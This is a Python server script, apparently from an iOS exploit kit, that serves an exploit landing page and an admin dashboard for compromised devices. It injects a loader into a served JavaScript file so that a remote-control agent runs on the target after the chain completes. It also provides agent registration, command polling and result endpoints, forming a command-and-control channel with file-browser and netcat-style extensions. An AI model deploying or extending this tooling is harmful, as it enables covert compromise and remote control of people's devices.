#!/usr/bin/env python3
"""sl0web.py -- exploit landing page + live device dashboard server.

A thin subclass of server.py's Handler.  Everything the original chain kit
serves (chain page, levers, beacons, /r/<tag>, /status, /live/*, /g, tools/)
keeps working unchanged; this server adds:

  GET  /                    exploit landing page (phone UI, one button)
  GET  /admin               real-time device monitor + remote tool console
  GET  /sl0/agent.js        remote-control agent injected at QEND
  *    /sl0/api/...         state / run start / agent polling / commands / SSE
  GET  /tools/halfboard_inject.js
                            original file + a loader for the agent (QEND only)

The chain page itself is never modified: the agent loads only after the
chain reaches QEND and halfboard_inject.js is fetched by the native-call glue.

Start:
  W18_UDID=<udid> .venv/bin/python sl0web.py [--port 8443] [--data DIR]
                                             [--no-boringfail]
"""
import argparse
import json
import os
import queue
import sys
import threading
import time
from http.server import ThreadingHTTPServer
from urllib.parse import parse_qsl, unquote, urlsplit, quote

ROOT = os.path.dirname(os.path.abspath(__file__))
WEB_DIR = os.path.join(ROOT, "web")

AGENT_LOADER = (
    "\n;/* sl0web: load the remote-control agent after halfboard_inject.js */\n"
    "(function(){try{if(window.__sl0AgentLoader)return;window.__sl0AgentLoader=1;"
    "var s=document.createElement('script');s.src='/sl0/agent.js?v='+Date.now();"
    "s.async=true;(document.head||document.documentElement).appendChild(s);"
    "}catch(e){}})();\n"
)

TYPES = {
    ".html": "text/html; charset=utf-8",
    ".js": "application/javascript; charset=utf-8",
    ".css": "text/css; charset=utf-8",
    ".json": "application/json; charset=utf-8",
    ".svg": "image/svg+xml",
    ".png": "image/png",
    ".ico": "image/x-icon",
}


def _qs(query):
    out = {}
    for k, v in parse_qsl(query or "", keep_blank_values=True):
        out[k] = v
    return out


# target_device() shells out to `pymobiledevice3 usbmux list` when its 20 s
# cache is cold (1-4 s).  The dashboard/SSE snapshot must never stall on that,
# so keep a slightly longer cache here and refresh it in the background.
_PARAMS_LOCK = threading.Lock()
_PARAMS_CACHE = {"at": 0.0, "doc": None, "busy": False}
_PARAMS_TTL = 45.0


def cached_params(w18, refresh=False):
    now = time.time()
    with _PARAMS_LOCK:
        doc = _PARAMS_CACHE["doc"]
        at = _PARAMS_CACHE["at"]
        us = bool(isinstance(doc, dict) and doc.get("os")
                  and doc.get("ok") is not False)
        need_sync = False
        background = False
        if doc is None or refresh:
            need_sync = True
        elif not us and not _PARAMS_CACHE["busy"] and (now - at) > 2.0:
            # previous attempt failed (usbmux hiccup / device briefly absent):
            # retry, but at most once every 2 s
            need_sync = True
        elif now - at > _PARAMS_TTL and not _PARAMS_CACHE["busy"]:
            background = True
            _PARAMS_CACHE["busy"] = True
    def usable(d):
        return bool(isinstance(d, dict) and d.get("os")
                    and d.get("ok") is not False)
    if need_sync:
        prev = doc
        try:
            fresh = w18.params_doc(refresh=True)
        except Exception as exc:
            fresh = {"ok": False, "why": "params failed: %r" % (exc,),
                     "levers": w18.LEVERS, "probe_levers": w18.PROBE_LEVERS,
                     "page": w18.PAGE, "os": "", "model": "", "build": "",
                     "udid": "", "source": "", "at": ""}
        if not usable(fresh) and usable(prev):
            # a transient usbmux hiccup must not erase the last good answer
            with _PARAMS_LOCK:
                _PARAMS_CACHE["at"] = time.time() - _PARAMS_TTL + 10.0
                _PARAMS_CACHE["busy"] = False
            fresh = dict(prev, stale=True)
        else:
            with _PARAMS_LOCK:
                _PARAMS_CACHE["doc"] = fresh
                _PARAMS_CACHE["at"] = time.time()
                _PARAMS_CACHE["busy"] = False
        return fresh
    if background:
        def work():
            try:
                fresh = w18.params_doc(refresh=True)
            except Exception:
                fresh = None
            with _PARAMS_LOCK:
                if isinstance(fresh, dict) and fresh.get("os") and fresh.get("ok") is not False:
                    _PARAMS_CACHE["doc"] = fresh
                    _PARAMS_CACHE["at"] = time.time()
                _PARAMS_CACHE["busy"] = False
        threading.Thread(target=work, daemon=True).start()
    return doc


LOG_SOURCES = ("server", "beacons", "decoded", "events", "page", "pwn")


def log_source_path(w18, src):
    return {
        "server": os.path.join(w18.DATA, "logs", "sl0web.log"),
        "beacons": w18.LOG,
        "decoded": w18.DECODED,
        "events": w18.EVENTS,
        "page": os.path.join(w18.DATA, "logs", "device-page.log"),
        "pwn": os.path.join(w18.DATA, "logs", "pwn-air.log"),
    }.get(src)


def tail_log_file(path, offset=-1, max_lines=300, max_bytes=262144, tail=False):
    """Bounded log-tail read used by the tester app.

    offset < 0 (or tail=True) returns the last max_lines lines and the current
    EOF offset.  Otherwise reads complete lines starting at byte offset and
    returns the offset after the last complete line consumed.
    """
    try:
        size = os.path.getsize(path)
    except OSError:
        return {"offset": 0, "size": 0, "lines": [], "eof": True,
                "missing": True, "truncated": False}
    if tail or offset < 0:
        window = 131072
        start = max(0, size - window)
        try:
            with open(path, "rb") as fh:
                fh.seek(start)
                data = fh.read(size - start)
        except OSError:
            return {"offset": 0, "size": 0, "lines": [], "eof": True,
                    "missing": True, "truncated": False}
        lines = data.decode("utf-8", "replace").splitlines()
        truncated = len(lines) > max_lines
        if truncated:
            lines = lines[-max_lines:]
        return {"offset": size, "size": size, "lines": lines, "eof": True,
                "truncated": truncated or start > 0}
    offset = max(0, int(offset or 0))
    if offset > size:
        offset = 0
    try:
        with open(path, "rb") as fh:
            fh.seek(offset)
            data = fh.read(min(max_bytes, size - offset))
    except OSError:
        return {"offset": offset, "size": size, "lines": [], "eof": True,
                "truncated": False}
    lines = []
    pos = 0
    while len(lines) < max_lines:
        nl = data.find(b"\n", pos)
        if nl < 0:
            break
        lines.append(data[pos:nl].decode("utf-8", "replace").rstrip("\r"))
        pos = nl + 1
    return {"offset": offset + pos, "size": size, "lines": lines,
            "eof": False, "truncated": False}


def build_handler(w18, hub):
    """Build the Handler subclass once server.py is imported in main()."""
    BEACON = w18.BEACON

    class Handler(w18.Handler):
        # ---------------------------------------------------------- plumbing
        def _record(self, code, size, event=None):
            path = urlsplit(self.path).path
            if (path.startswith("/sl0/")
                    or path in ("/", "/admin", "/admin/", "/dashboard",
                                "/dashboard/")):
                return
            return w18.Handler._record(self, code, size, event)

        def log_message(self, fmt, *args):
            # The tester app polls /sl0/api/logs + /sl0/api/state every ~0.6 s;
            # keep that noise out of sl0web.log (the app's "server" log pane).
            try:
                path = urlsplit(getattr(self, "path", "") or "").path
            except Exception:
                path = ""
            if path.startswith("/sl0/api/"):
                return
            return w18.Handler.log_message(self, fmt, *args)

        def _json(self, code, obj):
            body = json.dumps(obj, separators=(",", ":"),
                              ensure_ascii=False).encode("utf-8")
            return self._send(code, body, "application/json; charset=utf-8")

        def _web_file(self, name, ctype=None):
            fp = os.path.join(WEB_DIR, name)
            try:
                with open(fp, "rb") as fh:
                    data = fh.read()
            except OSError:
                return self._send(404, b"not found\n")
            ctype = ctype or TYPES.get(os.path.splitext(name)[1].lower(),
                                       "application/octet-stream")
            return self._send(200, data, ctype)

        def _read_json(self):
            try:
                n = int(self.headers.get("Content-Length") or 0)
            except (TypeError, ValueError):
                n = 0
            if n <= 0:
                return {}
            if n > 8 * 1024 * 1024:
                raise ValueError("request body too large")
            raw = self.rfile.read(n)
            if not raw:
                return {}
            try:
                doc = json.loads(raw.decode("utf-8", "replace"))
            except ValueError:
                raise ValueError("invalid JSON body")
            if not isinstance(doc, dict):
                raise ValueError("JSON body must be an object")
            return doc

        def _params(self, refresh=False):
            return cached_params(w18, refresh=bool(refresh))

        def _server_info(self):
            # Detect the machine's current IPv4(s) on every snapshot rather than
            # hardcoding an address; each host/network has a different IP.
            try:
                ips = w18.local_ipv4s()
            except Exception:
                ips = []
            try:
                origin = w18.request_origin(self.headers)
            except Exception:
                origin = ""
            host = (ips[0] if ips else "") or (w18.PUBLIC_HOST or "")
            return {
                "port": w18.PORT,
                "publicHost": w18.PUBLIC_HOST or "",
                "host": host,
                "localIPv4s": ips,
                "origin": origin,
                "url": (origin.rstrip("/") + "/") if origin else (
                    ("https://%s:%d/" % (host, w18.PORT)) if host else ""),
                "tlsMode": getattr(w18, "TLS_MODE", ""),
                "root": w18.ROOT,
                "data": w18.DATA,
                "started": hub.created,
                "now": time.time(),
                "extensions": {
                    "nc": True, "halfauto": True, "sysextras": True,
                    "halfboard": True, "filebrowser": True, "coreipc": True,
                },
            }

        def _snapshot(self, refresh=False, feed_limit=150, runs_limit=120):
            snap = hub.state_snapshot(feed_limit=feed_limit,
                                      runs_limit=runs_limit)
            snap["ok"] = True
            snap["params"] = self._params(refresh=refresh)
            snap["server"] = self._server_info()
            return snap

        # ----------------------------------------------------- beacon hook
        def _beacon(self):
            ip = self.client_address[0] if self.client_address else ""
            path = self.path
            res = w18.Handler._beacon(self)
            try:
                hub.ingest_beacon(ip, path)
            except Exception as exc:
                sys.stderr.write("sl0web: hub ingest failed: %r on %s\n"
                                 % (exc, path))
            return res

        # ------------------------------------------------------------ GET
        def _route(self):
            parts = urlsplit(self.path)
            path = parts.path
            if path.startswith("/sl0/"):
                return self._sl0_get(path, parts.query)
            if path in ("/", "/pwn", "/pwn/"):
                return self._web_file("pwn.html", "text/html; charset=utf-8")
            if path in ("/admin", "/admin/", "/dashboard", "/dashboard/"):
                return self._web_file("dashboard.html",
                                      "text/html; charset=utf-8")
            if path == "/sl0":
                return self._moved("/admin")
            if path == "/tools/halfboard_inject.js":
                fp = os.path.join(w18.ROOT, "tools", "halfboard_inject.js")
                try:
                    with open(fp, "rb") as fh:
                        data = fh.read()
                except OSError:
                    return self._send(404, b"not found\n")
                data = data + AGENT_LOADER.encode("utf-8")
                return self._send(200, data,
                                  "application/javascript; charset=utf-8")
            return w18.Handler._route(self)

        def _sl0_get(self, path, query):
            q = _qs(query)
            try:
                if path == "/sl0/agent.js":
                    return self._web_file("sl0-agent.js",
                                          "application/javascript; charset=utf-8")
                if path == "/sl0/api/state":
                    snap = self._snapshot(
                        refresh=bool(q.get("refresh")),
                        feed_limit=int(q.get("feed") or 150),
                        runs_limit=int(q.get("runs") or 120))
                    return self._json(200, snap)
                if path == "/sl0/api/params":
                    return self._json(200, self._params(refresh=bool(q.get("refresh"))))
                if path == "/sl0/api/runs":
                    limit = max(1, min(int(q.get("limit") or 120), 400))
                    with hub.lock:
                        runs = sorted(hub.runs.values(),
                                      key=lambda r: max(r.get("lastBeacon") or 0,
                                                        r.get("created") or 0),
                                      reverse=True)[:limit]
                        rows = [hub.run_brief(r) for r in runs]
                    return self._json(200, {"ok": True, "runs": rows})
                if path.startswith("/sl0/api/run/"):
                    tag = unquote(path[len("/sl0/api/run/"):])
                    run = hub.run_detail(tag)
                    if run is None:
                        return self._json(404, {"ok": False, "error": "unknown run"})
                    return self._json(200, {"ok": True, "run": run})
                if path == "/sl0/api/devices":
                    snap = hub.state_snapshot(feed_limit=0, runs_limit=0)
                    return self._json(200, {"ok": True, "devices": snap["devices"]})
                if path.startswith("/sl0/api/device/"):
                    rest = path[len("/sl0/api/device/"):].strip("/")
                    if rest.endswith("/commands"):
                        dev_id = unquote(rest[:-len("/commands")])
                        cmds = hub.device_command_list(dev_id)
                        if cmds is None:
                            return self._json(404, {"ok": False, "error": "unknown device"})
                        return self._json(200, {"ok": True, "commands": cmds})
                    dev = hub.device_detail(unquote(rest))
                    if dev is None:
                        return self._json(404, {"ok": False, "error": "unknown device"})
                    return self._json(200, {"ok": True, "device": dev})
                if path == "/sl0/api/cmd":
                    cmd = hub.get_command(str(q.get("cid") or ""))
                    if cmd is None:
                        return self._json(404, {"ok": False, "error": "unknown command"})
                    return self._json(200, {"ok": True, "command": cmd})
                if path == "/sl0/api/beacons":
                    rows = hub.feed_events(tag=q.get("tag") or None,
                                           limit=int(q.get("limit") or 200))
                    return self._json(200, {"ok": True, "events": rows})
                if path == "/sl0/api/logs":
                    src = str(q.get("src") or "server")
                    if src not in LOG_SOURCES:
                        return self._json(400, {"ok": False,
                                               "error": "unknown log source"})
                    try:
                        off = int(q.get("offset")) if q.get("offset") not in (None, "") else -1
                    except ValueError:
                        off = -1
                    tail = str(q.get("tail") or "").lower() in ("1", "true", "yes")
                    try:
                        mx = max(1, min(int(q.get("max") or 300), 2000))
                    except ValueError:
                        mx = 300
                    res = tail_log_file(log_source_path(w18, src), offset=off,
                                        max_lines=mx, tail=tail)
                    res.update({"ok": True, "src": src})
                    return self._json(200, res)
                if path == "/sl0/api/agent/poll":
                    dev_id = str(q.get("id") or "")
                    try:
                        wait = float(q.get("wait") or 15.0)
                    except ValueError:
                        wait = 15.0
                    try:
                        res = hub.poll_device(dev_id, q.get("tag") or "",
                                              self.client_address[0], wait)
                    except ValueError as exc:
                        return self._json(400, {"ok": False, "error": str(exc)})
                    return self._json(200, res)
                if path == "/sl0/api/stream":
                    return self._sse()
                if path in ("/sl0", "/sl0/"):
                    return self._moved("/admin")
                return self._json(404, {"ok": False, "error": "not found"})
            except Exception as exc:
                sys.stderr.write("sl0web: GET %s failed: %r\n" % (path, exc))
                try:
                    return self._json(500, {"ok": False, "error": str(exc)})
                except Exception:
                    return None

        # ----------------------------------------------------------- SSE
        def _sse(self):
            q = hub.subscribe()
            self.close_connection = True
            try:
                self.send_response(200)
                self.send_header("Content-Type",
                                 "text/event-stream; charset=utf-8")
                self.send_header("Cache-Control", "no-store")
                self.send_header("Connection", "close")
                self.send_header("X-Accel-Buffering", "no")
                self.end_headers()
                self.wfile.write(b"retry: 3000\n\n")
                snap = self._snapshot(feed_limit=150, runs_limit=120)
                self.wfile.write(("event: snapshot\ndata: %s\n\n"
                                  % json.dumps(snap, separators=(",", ":"),
                                               ensure_ascii=False)).encode("utf-8"))
                self.wfile.flush()
                while True:
                    try:
                        ev = q.get(timeout=10.0)
                    except queue.Empty:
                        ev = {"type": "ping", "now": time.time()}
                    data = ("event: %s\ndata: %s\n\n"
                            % (ev.get("type", "message"),
                               json.dumps(ev, separators=(",", ":"),
                                          ensure_ascii=False))).encode("utf-8")
                    self.wfile.write(data)
                    self.wfile.flush()
            except (BrokenPipeError, ConnectionResetError, ConnectionError,
                    OSError):
                pass
            finally:
                hub.unsubscribe(q)

        # ----------------------------------------------------------- POST
        def do_POST(self):
            parts = urlsplit(self.path)
            path = parts.path
            if path.startswith(BEACON):
                return w18.Handler.do_POST(self)
            if path.startswith("/sl0/api/"):
                try:
                    return self._sl0_post(path, parts.query)
                except ValueError as exc:
                    return self._json(400, {"ok": False, "error": str(exc)})
                except KeyError as exc:
                    return self._json(404, {"ok": False, "error": str(exc.args[0] if exc.args else exc)})
                except Exception as exc:
                    sys.stderr.write("sl0web: POST %s failed: %r\n" % (path, exc))
                    try:
                        return self._json(500, {"ok": False, "error": str(exc)})
                    except Exception:
                        return None
            return self._send(405, b"method not allowed\n")

        def _sl0_post(self, path, query):
            body = self._read_json()
            ip = self.client_address[0]
            if path == "/sl0/api/run/start":
                mode = "probe" if str(body.get("mode") or "").lower() in ("probe", "test") else "full"
                extra_levers = str(body.get("extra") or "").strip().strip("&")
                if extra_levers:
                    import re as _re
                    if (len(extra_levers) > 240
                            or not _re.match(r"^[A-Za-z0-9_=&.,%+-]+$", extra_levers)):
                        raise ValueError("bad extra levers")
                tag = hub.alloc_tag()
                origin = w18.request_origin(self.headers)
                extra = "halfauto=1&sysextras=1" + (("&" + extra_levers) if extra_levers else "")
                url = "%s/r/%s?m=%s&%s" % (origin.rstrip("/"),
                                           quote(tag, safe=""), mode, extra)
                ua = str(self.headers.get("User-Agent") or "")
                run = hub.create_run(tag, mode, url, ip, ua, source="web")
                params = self._params(refresh=False)
                out = {"ok": True, "tag": tag, "mode": mode, "url": url,
                       "extra": extra_levers,
                       "run": run, "os": params.get("os") or "",
                       "model": params.get("model") or "",
                       "build": params.get("build") or "",
                       "extensions": ["nc", "halfauto", "sysextras",
                                      "halfboard", "filebrowser", "coreipc"]}
                if not params.get("os"):
                    out["warn"] = ("target os unresolved on the server; "
                                   "pass --udid / W18_UDID for the attached device")
                return self._json(200, out)
            if path.startswith("/sl0/api/device/"):
                rest = path[len("/sl0/api/device/"):].strip("/")
                if not rest.endswith("/cmd"):
                    return self._json(404, {"ok": False, "error": "not found"})
                dev_id = unquote(rest[:-len("/cmd")])
                ctype = str(body.get("type") or "").strip()
                args = body.get("args")
                if args is None:
                    args = {}
                cmd = hub.enqueue_command(dev_id, ctype, args)
                return self._json(200, {"ok": True, "cid": cmd["cid"],
                                        "command": cmd})
            if path == "/sl0/api/agent/register":
                brief = hub.register_device(body, ip)
                return self._json(200, {"ok": True, "id": brief["id"],
                                        "now": time.time()})
            if path == "/sl0/api/agent/heartbeat":
                brief = hub.touch_device(body, ip)
                return self._json(200, {"ok": True, "id": brief["id"],
                                        "now": time.time()})
            if path == "/sl0/api/agent/result":
                cmd = hub.command_result(body)
                return self._json(200, {"ok": True, "cid": cmd["cid"],
                                        "now": time.time()})
            if path == "/sl0/api/agent/log":
                n = hub.append_page_logs(str(body.get("id") or ""),
                                         str(body.get("tag") or ""),
                                         body.get("entries"))
                return self._json(200, {"ok": True, "accepted": n})
            return self._json(404, {"ok": False, "error": "not found"})

    return Handler


def parse_args(argv=None):
    ap = argparse.ArgumentParser(
        description="sl0pra1n web exploit server + live dashboard")
    ap.add_argument("--port", type=int, default=None,
                    help="HTTPS port (default W18_PORT or 8443)")
    ap.add_argument("--host", default="0.0.0.0", help="bind address")
    ap.add_argument("--udid", default=None,
                    help="target device UDID (default W18_UDID / server default)")
    ap.add_argument("--data", default=None,
                    help="runtime data dir (default W18_DATA or ./data)")
    ap.add_argument("--no-boringfail", action="store_true",
                    help="disable the boringfail TLS path; use the local CA")
    ap.add_argument("--check", action="store_true",
                    help="validate files and TLS bootstrap, then exit")
    return ap.parse_args(argv)


def main(argv=None):
    ns = parse_args(argv)
    if ns.port is not None:
        os.environ["W18_PORT"] = str(ns.port)
    if ns.data:
        os.environ["W18_DATA"] = os.path.abspath(os.path.expanduser(ns.data))
    if ns.udid:
        os.environ["W18_UDID"] = ns.udid
    if ns.no_boringfail:
        os.environ["W18_BORINGFAIL"] = "0"

    if ROOT not in sys.path:
        sys.path.insert(0, ROOT)
    import server as w18
    import sl0hub

    for name in ("pwn.html", "dashboard.html", "sl0-agent.js"):
        fp = os.path.join(WEB_DIR, name)
        if not os.path.isfile(fp):
            raise SystemExit("sl0web: missing %s" % fp)

    w18.ensure_data_tree()
    try:
        detected_ips = w18.local_ipv4s()
        ip = detected_ips[0]
    except Exception:
        detected_ips = []
        ip = "127.0.0.1"
    ctx, plan = w18.build_tls_context(
        ip, w18.DATA,
        enable_boringfail=(False if ns.no_boringfail else None),
        no_ticket=False)
    for warning in plan.warnings:
        sys.stderr.write("sl0web tls: WARN %s\n" % warning)

    hub = sl0hub.Hub(w18)
    Handler = build_handler(w18, hub)

    class Server(ThreadingHTTPServer):
        daemon_threads = True
        allow_reuse_address = True

    srv = Server((ns.host, w18.PORT), Handler)
    srv.hub = hub
    srv.socket = ctx.wrap_socket(srv.socket, server_side=True)

    host_out = w18.PUBLIC_HOST or ip
    print("sl0web: https://%s:%d/  landing  |  /admin  dashboard  (tls=%s)"
          % (host_out, w18.PORT, getattr(w18, "TLS_MODE", plan.mode)))
    if detected_ips:
        print("sl0web: detected IPv4(s): %s%s"
              % (", ".join(detected_ips),
                 "  (override PUBLIC_HOST=%s)" % w18.PUBLIC_HOST
                 if w18.PUBLIC_HOST else ""))
    print("sl0web: root=%s data=%s hub=%s" % (w18.ROOT, w18.DATA, hub.data_dir))
    sys.stdout.flush()
    if ns.check:
        srv.server_close()
        return 0
    # warm the target-device params cache (first usbmux read can take seconds)
    threading.Thread(target=cached_params, args=(w18, False), daemon=True).start()
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        pass
    finally:
        try:
            srv.server_close()
        except Exception:
            pass
    return 0


if __name__ == "__main__":
    sys.exit(main())
